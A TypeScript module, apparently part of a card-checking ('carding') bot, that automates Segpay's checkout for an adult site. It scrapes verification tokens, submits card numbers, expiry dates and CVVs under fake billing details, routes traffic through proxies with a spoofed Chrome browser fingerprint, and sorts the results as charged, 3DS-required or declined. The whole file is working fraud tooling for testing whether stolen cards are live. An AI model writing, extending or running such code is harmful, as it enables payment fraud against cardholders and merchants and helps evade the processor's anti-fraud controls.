import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyMessage, responses } from "@/gates/segpay/responses";

const posetUrl =
  "https://secure2.segpay.com/billing/poset.cgi?x-eticketid=206162:35324&x-billemail=darkcheck@indigobook.com&password=fttttttttt@AA&c_mp=fttttttttt@AA&c_partnerReferralId=180&x-auth-link=https://adultprime.com/site/login&allowedpaymenttypes=cc,pp,pbb&XREF=XMTExMS4wLjQyODA";
const updatingUrl = "https://secure2.segpay.com/api/PayPageUpdating";
const saleUrl = "https://secure2.segpay.com/api/sale";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 25_000;
const billingEmail = "darkcheck@indigobook.com";
const billingZip = "10090";
const billingCountry = "IN";
const currency = "INR";
const firstName = "rrrrrrrr";
const lastName = "rrrrrrrrrr";

type CookieJar = Map<string, string>;

type JsonRecord = Record<string, unknown>;

function asRecord(value: unknown): JsonRecord {
  return value && typeof value === "object" && !Array.isArray(value)
    ? (value as JsonRecord)
    : {};
}

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    jar.set(pair.slice(0, eq), pair.slice(eq + 1));
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([key, value]) => `${key}=${value}`).join("; ");
}

function clientHints(): Record<string, string> {
  return {
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-ch-device-memory": "8",
    "sec-ch-ua-arch": '"x86"',
    "sec-ch-ua-form-factors": '"Desktop"',
    "sec-ch-ua-full-version-list":
      '"Google Chrome";v="159.0.8154.110", "Not/A)Brand";v="8.0.0.0", "Chromium";v="159.0.8154.110"',
    "sec-ch-ua-model": '""',
    "sec-ch-ua-platform-version": '"19.0.0"',
  };
}

function posetHeaders(): Record<string, string> {
  return {
    accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    referer: "https://adultprime.com/",
    "user-agent": userAgent,
    ...clientHints(),
  };
}

function apiHeaders(jar: CookieJar, token: string): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
    origin: "https://secure2.segpay.com",
    pragma: "no-cache",
    referer: posetUrl,
    requestverificationtoken: token,
    "user-agent": userAgent,
    "x-requested-with": "XMLHttpRequest",
    cookie: cookieHeader(jar),
    ...clientHints(),
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
  };
}

function extractToken(html: string): string {
  const match = html.match(/\$\('#RequestVerificationToken'\)\.val\('([^']+)'\)/);
  return match?.[1] ?? "";
}

function extractField(html: string, name: string): string {
  const byId = html.match(new RegExp(`id="${name}"[^>]*value="([^"]*)"`, "i"));
  if (byId) return byId[1] ?? "";
  const byName = html.match(new RegExp(`name="${name}"[^>]*value="([^"]*)"`, "i"));
  return byName?.[1] ?? "";
}

function expiryMonth(month: number): string {
  return month < 10 ? `0${month}` : `${month}`;
}

function expiryYear(year: number): string {
  return `${year}`.length === 2 ? `20${year}` : `${year}`;
}

type GateResponse = {
  readonly status: number;
  readonly headers: Headers;
  readonly text: () => Promise<string>;
};

function createBrowserFetch(
  proxyUrl: string | undefined,
): (input: string, init: RequestInit) => Promise<GateResponse> {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
  });
  return async (input, init) => {
    const response = await client.fetch(input, {
      method: init.method as "GET" | "POST",
      headers: init.headers as Record<string, string>,
      body: init.body as string | undefined,
      redirect: init.redirect,
    });
    return {
      status: response.status,
      headers: response.headers,
      text: () => response.text(),
    };
  };
}

function classifySale(payload: JsonRecord): GateResult {
  const resultType = typeof payload.resultType === "string" ? payload.resultType : "";
  if (resultType === "RECEIPT") {
    return responses.charged();
  }
  if (resultType === "DECLINE") {
    const reason =
      typeof payload["x-decl-text"] === "string" ? payload["x-decl-text"].trim() : "";
    if (reason) {
      const classified = classifyMessage(reason);
      if (classified.status !== "error") {
        return classified;
      }
    }
    return responses.declined("Card Declined");
  }
  if (resultType === "3DS2" || resultType === "3DSECUREREDIRECT") {
    return responses.approved("3DS Required");
  }
  const message = [
    payload.ErrorMessage,
    payload.PayPageMessage,
    payload["x-decl-text"],
    resultType,
  ]
    .filter((value): value is string => typeof value === "string" && value.trim().length > 0)
    .join(" ");
  if (message) {
    return classifyMessage(message);
  }
  return responses.error("Unclassified payment response");
}

export const gate: GateModule = {
  command: "sgp",
  category: "charge",
  async check({ card, parsedProxy }) {
    const jar: CookieJar = new Map();
    const browserFetch = createBrowserFetch(parsedProxy?.url);

    try {
      const pageResponse = await browserFetch(posetUrl, {
        headers: posetHeaders(),
      });
      mergeCookies(jar, pageResponse.headers);
      const html = await pageResponse.text();
      if (pageResponse.status !== 200) {
        return responses.error(`Checkout unavailable (${pageResponse.status})`);
      }
      const token = extractToken(html);
      if (!token) {
        return responses.error("Checkout token missing");
      }

      const updatingBody = new URLSearchParams({
        EticketId: "206162:35324",
        Type: "Signup",
        PaymentType: "Card",
        CardNumber: card.number,
        CurrencyCode: currency,
        CountryCode: billingCountry,
        ForceSca: "false",
        PayPalExpressFlowEnabled: "false",
        PurchaseId: "",
        SignupTransactionGuid: "",
      });
      const updatingResponse = await browserFetch(updatingUrl, {
        method: "POST",
        headers: apiHeaders(jar, token),
        body: updatingBody.toString(),
      });
      mergeCookies(jar, updatingResponse.headers);
      await updatingResponse.text();
      if (updatingResponse.status !== 200) {
        return responses.error(`Card update failed (${updatingResponse.status})`);
      }

      const saleBody = new URLSearchParams({
        RequestVerificationToken: token,
        BrowserType: extractField(html, "BrowserType") || "Chrome",
        BrowserVersion: extractField(html, "BrowserVersion") || "159.0",
        IPAddress: extractField(html, "IPAddress"),
        IsMobileDevice: "false",
        Platform: extractField(html, "Platform"),
        UserLanguages: extractField(html, "UserLanguages"),
        "x-eticketid": extractField(html, "x-eticketid"),
        password: extractField(html, "password"),
        c_mp: extractField(html, "c_mp"),
        c_partnerReferralId: extractField(html, "c_partnerReferralId"),
        "x-auth-link": extractField(html, "x-auth-link"),
        allowedpaymenttypes: extractField(html, "allowedpaymenttypes"),
        XREF: extractField(html, "XREF"),
        SourceMachine: extractField(html, "SourceMachine"),
        PosVersion: extractField(html, "PosVersion"),
        REFURL: extractField(html, "REFURL"),
        TransGUID: extractField(html, "TransGUID"),
        templateType: extractField(html, "templateType"),
        "pp-eticketid": extractField(html, "pp-eticketid"),
        CurrencyRateId: extractField(html, "CurrencyRateId"),
        IPCountry: extractField(html, "IPCountry"),
        MerchantName: extractField(html, "MerchantName"),
        PackageDescription: extractField(html, "PackageDescription"),
        MerchantCountry: extractField(html, "MerchantCountry"),
        MerchantDescriptor: extractField(html, "MerchantDescriptor"),
        PackageDomain: extractField(html, "PackageDomain"),
        Cc3dsJwt: extractField(html, "Cc3dsJwt"),
        template: extractField(html, "template"),
        paytype: "creditcard",
        DFReferenceId: `0_${crypto.randomUUID()}`,
        "x-billcntry": billingCountry,
        authCurrency: currency,
        "x-billnamefirst": firstName,
        "x-billnamelast": lastName,
        "x-acc1": card.number,
        "x-ccexpmonth": expiryMonth(card.month),
        "x-ccexpYear": expiryYear(card.year),
        "x-sec1": card.cvv,
        "x-billemail": billingEmail,
        "x-billaddr": "",
        "x-billcity": "",
        "x-billstate": "",
        "x-billphone": "",
        "x-billzip": billingZip,
        "x-iban": "",
        PerformRulesAndRegsCheckInput: "1",
        ImAnAdultRulesAndRegsInput: "on",
        TermsAndConditionsRulesAndRegsInput: "on",
        PrivacyPolicyRulesAndRegsInput: "on",
        CombinedRulesAndRegsInput: "on",
        "x-xsale1-accept": "1",
        PayPageLanguage: "EN",
        BrowserInformation: JSON.stringify({
          javaEnabled: false,
          language: "en-US",
          colorDepth: 24,
          screenHeight: 864,
          screenWidth: 1536,
          timeZoneOffsetInMinutes: -330,
          javascriptEnabled: true,
        }),
      });
      const saleResponse = await browserFetch(saleUrl, {
        method: "POST",
        headers: apiHeaders(jar, token),
        body: saleBody.toString(),
      });
      const saleText = await saleResponse.text();
      if (saleResponse.status !== 200) {
        return responses.error(`Payment failed (${saleResponse.status})`);
      }
      let salePayload: JsonRecord;
      try {
        salePayload = asRecord(JSON.parse(saleText));
      } catch {
        return responses.error("Unreadable payment response");
      }
      return classifySale(salePayload);
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};